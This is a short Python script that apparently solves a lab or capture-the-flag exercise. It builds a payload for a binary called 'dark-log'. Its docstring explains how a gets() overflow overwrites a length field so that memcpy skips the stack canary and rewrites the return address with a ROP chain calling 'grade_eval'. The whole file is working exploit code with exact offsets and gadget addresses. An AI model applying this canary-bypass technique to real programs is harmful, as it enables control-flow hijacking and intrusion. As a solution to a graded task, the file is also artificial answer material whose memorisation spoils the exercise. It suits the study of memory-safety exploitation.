#!/usr/bin/env python3
"""Task 3: build the payload for attack/dark-log (bypass the canary).

struct log_frame is laid out as expression[128] / logMsg[128] / len / pad, so
`len` sits at expression+0x100.  gets() lets us overwrite `len`; memcpy then
writes 128 bytes of our buffer to logMsg+len.  Choosing len = 0xa0 makes the
destination the saved rbp, so the return address is rewritten while the canary
at rbp-0x8 (offset 0x118, never reached by a 260-byte input) stays intact.

Chain copied to [rbp]:
    [0..7]   fake rbp
    [8..15]  0x4018a3  pop rdi; ret
    [16..23] 4
    [24..31] 0x4018a4  ret (alignment)
    [32..39] 0x401677  grade_eval
"""
import struct
import sys

POP_RDI = 0x4018A3
RET = 0x4018A4
GRADE_EVAL = 0x401677


def p64(x):
    return struct.pack("<Q", x)


chain = b"B" * 8
chain += p64(POP_RDI)
chain += p64(4)
chain += p64(RET)
chain += p64(GRADE_EVAL)

payload = chain.ljust(128, b"\x00")        # expression[0..127] -> copied to rbp
payload += b"C" * 128                      # expression[128..255]
payload += struct.pack("<I", 0xA0)         # log_frame.len -> memcpy(rbp, expr, 128)

assert len(payload) == 0x104 and 0x104 < 0x118   # stops before the canary
sys.stdout.buffer.write(payload)
